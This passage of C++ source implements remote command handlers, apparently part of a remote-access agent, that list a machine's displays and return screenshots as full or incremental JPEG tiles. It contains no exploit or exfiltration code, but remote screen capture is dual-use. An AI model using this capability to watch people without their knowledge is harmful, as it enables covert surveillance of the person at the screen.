    // Signal the main loop to stop after sending this response.
    context->shouldExit = true;
}

VOID Handle_GetDisplaysCommand([[maybe_unused]] PCHAR command, [[maybe_unused]] USIZE commandLength, PPCHAR response, PUSIZE responseLength, Context *context)
{
    LOG_INFO("Handling GetDisplaysCommand.");

    if (context->screenCaptureContext == nullptr)
        context->screenCaptureContext = new ScreenCaptureContext();

    // Getting the list of display devices and validating the result
    auto displays = Screen::GetDevices();
    if (!displays)
    {
        LOG_ERROR("Failed to enumerate display devices");
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }
    LOG_INFO("Display devices enumerated successfully with %u display(s)", displays.Value().Count);

    ScreenDeviceList &deviceList = displays.Value();
    context->screenCaptureContext->DeviceList = deviceList;

    // Prepare the response buffer - writing status code, device count and array of ScreenDevice structures
    *responseLength += sizeof(deviceList.Count) + (USIZE)(deviceList.Count * sizeof(ScreenDevice));
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        LOG_ERROR("Failed to allocate the GetDisplays response for %u display(s)", deviceList.Count);
        *responseLength = 0;
        return;
    }
    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);
    writer.Write<UINT32>(deviceList.Count);
    writer.WriteBytes(Span<const UINT8>((const UINT8 *)deviceList.Devices, (USIZE)(deviceList.Count * sizeof(ScreenDevice))));

    LOG_INFO("GetDisplays: %u display(s)", deviceList.Count);
}

VOID JpegCallback(PVOID context, PVOID data, INT32 size)
{
    JpegBuffer *jpegBuffer = (JpegBuffer *)context;

    if (jpegBuffer->allocationFailed)
        return;

    if (data == nullptr)
        jpegBuffer->Initialize(size);

    if (jpegBuffer->allocationFailed)
        return;

    // Grow the reusable JPEG buffer when this chunk no longer fits.
    if ((USIZE)jpegBuffer->offset + (USIZE)size > jpegBuffer->size)
    {
        USIZE newSize = Math::Max((USIZE)jpegBuffer->size * 2, (USIZE)jpegBuffer->offset + (USIZE)size);
        if (newSize > 0xFFFFFFFF)
            newSize = 0xFFFFFFFF;
        jpegBuffer->EnsureCapacity((UINT32)newSize);
        if (jpegBuffer->allocationFailed)
            return;
    }

    Memory::Copy(jpegBuffer->outputBuffer + jpegBuffer->offset, data, (USIZE)size);
    jpegBuffer->offset += (UINT32)size;
}

// Builds the zero-section idle reply [status:u32][count:u32 = 0]; shared by
// the gate-proven and the diff-detected unchanged-frame paths
static BOOL WriteIdleScreenshotResponse(PPCHAR response, PUSIZE responseLength)
{
    *responseLength = sizeof(UINT32) + sizeof(UINT32);
    *response = new CHAR[*responseLength];
    if (*response == nullptr)
    {
        *responseLength = 0;
        return false;
    }
    BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);
    writer.Write<UINT32>(0);
    return true;
}

/// @brief Append target for encoding a dirty rect straight into the reply packet
struct PacketJpegContext
{
    Buffer<CHAR> *packet;
    BOOL failed;
};

// JPEG write sink for the incremental reply: compressed bytes are appended
// directly into the persistent packet. JpegEncoder::Encode takes a void
// callback, so the flag carries any allocation failure to the caller — the
// same pattern as JpegBuffer::allocationFailed
VOID PacketJpegCallback(PVOID context, PVOID data, INT32 size)
{
    PacketJpegContext *encodeContext = (PacketJpegContext *)context;

    if (encodeContext->failed)
        return;

    if (!encodeContext->packet->Append(Span<const CHAR>((const CHAR *)data, (USIZE)size)))
        encodeContext->failed = true;
}

VOID Handle_GetScreenshotCommand(PCHAR command, USIZE commandLength, PPCHAR response, PUSIZE responseLength, Context *context)
{
    if (commandLength < 3 * sizeof(UINT32))
    {
        WriteErrorDetailResponse(response, responseLength, Error(Error::Command_Invalid));
        return;
    }
    // Retrieve parameters from command buffer
    auto displayIndex = *(PUINT32)(command);
    auto quality = *(PUINT32)(command + sizeof(UINT32));
    auto isFullScreen = *(PUINT32)(command + sizeof(UINT32) + sizeof(UINT32));
    LOG_INFO("Handling GetScreenshotCommand for display index: %u, quality: %u, isFullScreen: %u", displayIndex, quality, isFullScreen);

    // Ensure the screen capture context exists - create it if it doesn't, and validate the result
    if (context->screenCaptureContext == nullptr)
        context->screenCaptureContext = new ScreenCaptureContext();

    if (context->screenCaptureContext == nullptr)
    {
        LOG_ERROR("Failed to allocate the screen capture context");
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    if (context->screenCaptureContext->DeviceList.Count == 0)
    {
        auto displays = Screen::GetDevices();
        if (!displays)
        {
            LOG_ERROR("Failed to enumerate display devices");
            WriteErrorResponse(response, responseLength, StatusCode::StatusError);
            return;
        }
        context->screenCaptureContext->DeviceList = displays.Value();
        LOG_INFO("Display devices enumerated successfully with %u display(s)", context->screenCaptureContext->DeviceList.Count);
    }

    if (displayIndex >= context->screenCaptureContext->DeviceList.Count)
    {
        LOG_ERROR("Display index %u out of range (%u displays)", displayIndex, context->screenCaptureContext->DeviceList.Count);
        WriteErrorDetailResponse(response, responseLength, Error(Error::Command_Invalid));
        return;
    }

    const ScreenDevice &device = context->screenCaptureContext->DeviceList.Devices[displayIndex];

    // Re-init also when the refreshed display count changed: the old array
    // was sized for the old count and a higher index would walk past it
    if (context->screenCaptureContext->GraphicsList.count !=
        context->screenCaptureContext->DeviceList.Count)
        context->screenCaptureContext->GraphicsList.Init(context->screenCaptureContext->DeviceList.Count);

    // The alloc may have failed (count stays 0 and is retried) — never index
    // the array before it is known to exist
    if (context->screenCaptureContext->GraphicsList.graphicsArray == nullptr)
    {
        LOG_ERROR("Failed to allocate the per-display graphics list");
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    Graphics &graphics = context->screenCaptureContext->GraphicsList.graphicsArray[displayIndex];

    // Unconditional: Init is a no-op unless the buffers are missing or the
    // display dimensions changed (a mode change after a display-list refresh
    // must reallocate, not reuse the old-mode buffers)
    graphics.Init(device);

    if (!graphics.IsInitialized())
    {
        LOG_ERROR("Failed to allocate screenshot buffers for display index: %u", displayIndex);
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    // Persistent capture resources (Windows GDI reuse): created on first use;
    // the platform layer rebuilds them in place on mode changes and failures.
    // A display swap at the same list index retires the old monitor's state —
    // its cached DC and diff base describe a different screen
    if (graphics.captureState == nullptr || !graphics.deviceKnown ||
        graphics.deviceLeft != device.Left || graphics.deviceTop != device.Top)
    {
        // A different display in this slot differs from the old base
        // everywhere — force one full frame and re-baseline the gate. Only
        // on a real coordinate change: stateless platforms hit the null-state
        // case on EVERY capture and must keep incremental replies
        if (graphics.deviceKnown &&
            (graphics.deviceLeft != device.Left || graphics.deviceTop != device.Top))
        {
            graphics.baseInvalid = true;
            graphics.lastFrameClean = false;
        }
        graphics.ReleaseCaptureState();
        auto state = Screen::CreateCaptureState(device);
        if (state)
            graphics.captureState = state.Value();
        graphics.deviceLeft = device.Left;
        graphics.deviceTop = device.Top;
        graphics.deviceKnown = true;
    }

    // A fresh diff base (first frame or a display-mode change) cannot prove
    // equivalence with the receiver — black regions read as unchanged against
    // the zeroed base — so reply one full frame to resynchronize
    BOOL forceFullFrame = isFullScreen || graphics.baseInvalid;

    // Capture policy: low-quality streams may use 16bpp capture (the platform
    // layer decides per machine via its one-time probe); after a clean frame
    // the change gate may prove the screen unchanged and skip the readback
    CaptureOptions captureOptions;
    captureOptions.BitsPerPixel = (quality < CaptureDepthQualityThreshold) ? 16 : 32;
    captureOptions.AllowSkip = !forceFullFrame && graphics.lastFrameClean;
    CaptureStatus captureStatus;
    Memory::Zero(&captureStatus, sizeof(captureStatus));

    if (!Screen::Capture(device, Span<RGB>(graphics.currentScreenshot, device.Width * device.Height),
                         graphics.captureState, &captureOptions, &captureStatus))
    {
        LOG_ERROR("Failed to capture the screen for display index: %u", displayIndex);
        // The capture may have failed after the change gate advanced its
        // baseline; force a re-baseline before the gate may skip again
        graphics.lastFrameClean = false;
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    // Gate-proven unchanged frame: the frame buffer was not written, so the
    // diff base still matches the receiver — reply the empty section list
    // without diffing or encoding anything
    if (captureStatus.FrameUnchanged)
    {
        if (!WriteIdleScreenshotResponse(response, responseLength))
        {
            LOG_ERROR("Failed to allocate the empty screenshot response for display index: %u", displayIndex);
            return;
        }
        graphics.lastFrameClean = true;
        return;
    }

    // In case of full screen request, encode the whole screenshot as JPEG and send it back.
    // A depth switch (16<->32bpp capture) or a rebuilt base invalidates the
    // diff base, so it takes the same full-frame path to rebuild the receiver
    // canvas
    if (forceFullFrame || captureStatus.DepthChanged)
    {
        graphics.jpegBuffer.Reset();
        graphics.jpegBuffer.ReserveForImage(device.Width, device.Height);
        auto encodeResult = JpegEncoder::Encode(JpegCallback, &graphics.jpegBuffer, (INT32)quality, (INT32)device.Width, (INT32)device.Height, 3, Span<const UINT8>((UINT8 *)graphics.currentScreenshot, device.Width * device.Height * sizeof(RGB)));
        if (encodeResult.IsErr() || graphics.jpegBuffer.allocationFailed)
        {
            LOG_ERROR("Failed to encode the screenshot for display index: %u", displayIndex);
            WriteErrorResponse(response, responseLength, StatusCode::StatusError);
            return;
        }

        // SwapFrames below commits the diff base only once the response is
        // allocated; the flag drop must also hold on the alloc-failure path
        graphics.lastFrameClean = false;

        Rectangle rect(0, 0, graphics.jpegBuffer.offset, graphics.jpegBuffer.outputBuffer);

        // We are sending the full JPEG data in one segment, so the segment count is 1
        UINT32 countOfSegments = 1;

        *responseLength += sizeof(countOfSegments) + sizeof(rect.x) + sizeof(rect.y) + sizeof(rect.sizeOfData) + graphics.jpegBuffer.offset;
        *response = new CHAR[*responseLength];
        if (*response == nullptr)
        {
            LOG_ERROR("Failed to allocate the screenshot response (%u bytes of JPEG data)", graphics.jpegBuffer.offset);
            *responseLength = 0;
            return;
        }
        graphics.SwapFrames();
        graphics.baseInvalid = false; // full frame shipped — base now matches the receiver
        BinaryWriter writer{Span<UINT8>((UINT8 *)*response, *responseLength)};
        writer.Write<UINT32>(StatusCode::StatusSuccess);
        writer.Write<UINT32>(countOfSegments);
        rect.toBuffer(writer.GetAddress() + writer.GetOffset());
        return;
    }

    // Fused diff + tile detection in one pass. Threshold of 24 ignores minor
    // JPEG compression artifacts from prior frames; early exit stops each
    // tile's scan at its first dirty pixel (no bidiff map materialized).
    // Clean tiles carrying sub-threshold drift are reverted inside, keeping
    // the diff base equal to what the receiver has (slow changes accumulate
    // until they cross the threshold instead of being silently absorbed).
    auto dirtyResult = ImageProcessor::FindDirtyRects(
        Span<RGB>(graphics.currentScreenshot, device.Width * device.Height),
        Span<const RGB>(graphics.screenshot, device.Width * device.Height),
        device.Width, device.Height, 64, 24);
    if (dirtyResult.IsErr())
    {
        LOG_ERROR("Failed to find dirty rectangles for display index: %u", displayIndex);
        // The gate baselined this frame but the reply never syncs the receiver
        graphics.lastFrameClean = false;
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }
    auto &dirtyRects = dirtyResult.Value();

    // Identical frames: reply success with an empty section list — skip all
    // packet allocation and encoding work
    if (dirtyRects.Count == 0)
    {
        dirtyRects.Free();
        if (!WriteIdleScreenshotResponse(response, responseLength))
        {
            LOG_ERROR("Failed to allocate the empty screenshot response for display index: %u", displayIndex);
            return;
        }
        graphics.lastFrameClean = true;
        return;
    }

    // Dirty frame on every path from here (success or a mid-encode error):
    // the receiver may end up with content the gate's baseline does not
    // reflect, so the gate must re-baseline before it may skip again
    graphics.lastFrameClean = false;

    // Persistent packet buffer, reused across frames: Init() runs on the
    // first frame and after every reply (Release empties the buffer); after
    // an aborted encode the buffer is kept and only Reset() runs, so
    // capacity is retained.
    // Sized to the actual rects (screen-content JPEG fits ~1/8 of raw RGB
    // plus header slack, the ReserveForImage heuristic) instead of a flat
    // w*h/2; underestimates still grow by doubling. The first UINT32 is the
    // status code, the second the rect count — both are written last, once
    // the final size is known.
    USIZE packetCapacity = *responseLength + sizeof(UINT32) + sizeof(UINT32);
    for (UINT32 i = 0; i < dirtyRects.Count; i++)
    {
        const DirtyRect &dr = dirtyRects.Rects[i];
        packetCapacity += (USIZE)dr.Width * dr.Height * 3 / 8 + 4096 + sizeof(UINT32) * 3;
    }
    BOOL packetReady = (graphics.packet.Data != nullptr) || graphics.packet.Init(packetCapacity);
    if (packetReady)
    {
        graphics.packet.Reset();
        packetReady = graphics.packet.Resize(sizeof(UINT32) + sizeof(UINT32));
    }
    if (!packetReady)
    {
        dirtyRects.Free();
        LOG_ERROR("Failed to allocate the screenshot packet for display index: %u", displayIndex);
        WriteErrorResponse(response, responseLength, StatusCode::StatusError);
        return;
    }

    for (UINT32 i = 0; i < dirtyRects.Count; i++)
    {
        const DirtyRect &dr = dirtyRects.Rects[i];
        INT32 rectWidth = (INT32)dr.Width;
        INT32 rectHeight = (INT32)dr.Height;

        // Placeholder [x, y, jpegLen] header — the jpeg length is known only
        // after the encode, so it is patched in place below
        USIZE headerOffset = graphics.packet.Size;
        UINT32 rectHeader[3] = {dr.X, dr.Y, 0};
        if (!graphics.packet.Append(Span<const CHAR>((const CHAR *)rectHeader, sizeof(rectHeader))))
        {
            dirtyRects.Free();
            LOG_ERROR("Failed to grow the screenshot packet for display index: %u", displayIndex);
            WriteErrorResponse(response, responseLength, StatusCode::StatusError);
            return;
        }

        // Encode straight out of the frame buffer (stride = frame width) — no
        // per-rect row gather into a staging buffer; compressed bytes land
        // directly in the packet via the callback below
        PacketJpegContext encodeContext;
        encodeContext.packet = &graphics.packet;
        encodeContext.failed = false;
        auto encodeResult = JpegEncoder::Encode(
            PacketJpegCallback, &encodeContext, (INT32)quality, rectWidth, rectHeight, 3,
            Span<const UINT8>((UINT8 *)(graphics.currentScreenshot + (USIZE)dr.Y * device.Width + dr.X),
                              ((USIZE)device.Width * device.Height - ((USIZE)dr.Y * device.Width + dr.X)) * sizeof(RGB)),
            (INT32)device.Width);
        if (encodeResult.IsErr() || encodeContext.failed)
        {
            dirtyRects.Free();
            LOG_ERROR("Failed to encode the screenshot for display index: %u", displayIndex);
            WriteErrorResponse(response, responseLength, StatusCode::StatusError);
            return;
        }

        // Patch the real jpeg length into the rect header
        UINT32 jpegLength = (UINT32)(graphics.packet.Size - headerOffset - sizeof(rectHeader));
        Memory::Copy(graphics.packet.Data + headerOffset + sizeof(UINT32) * 2, &jpegLength, sizeof(jpegLength));
    }

    // Clean tiles with sub-threshold drift were reverted to the previous frame
    // inside FindDirtyRects, so it matches the receiver's canvas and becomes
    // the comparison base by pointer swap (no full-frame copy)
    graphics.SwapFrames();

    // Fill in the response header over the finished packet, then hand the exact
    // accumulated array to the caller (the caller deletes[] *response). Release
    // detaches the buffer, so the next reply re-initializes it
    BinaryWriter writer{Span<UINT8>((UINT8 *)graphics.packet.Data, graphics.packet.Size)};
    writer.Write<UINT32>(StatusCode::StatusSuccess);
    writer.Write<UINT32>(dirtyRects.Count);

    *responseLength = graphics.packet.Size;
    *response = graphics.packet.Release();

    dirtyRects.Free();
}
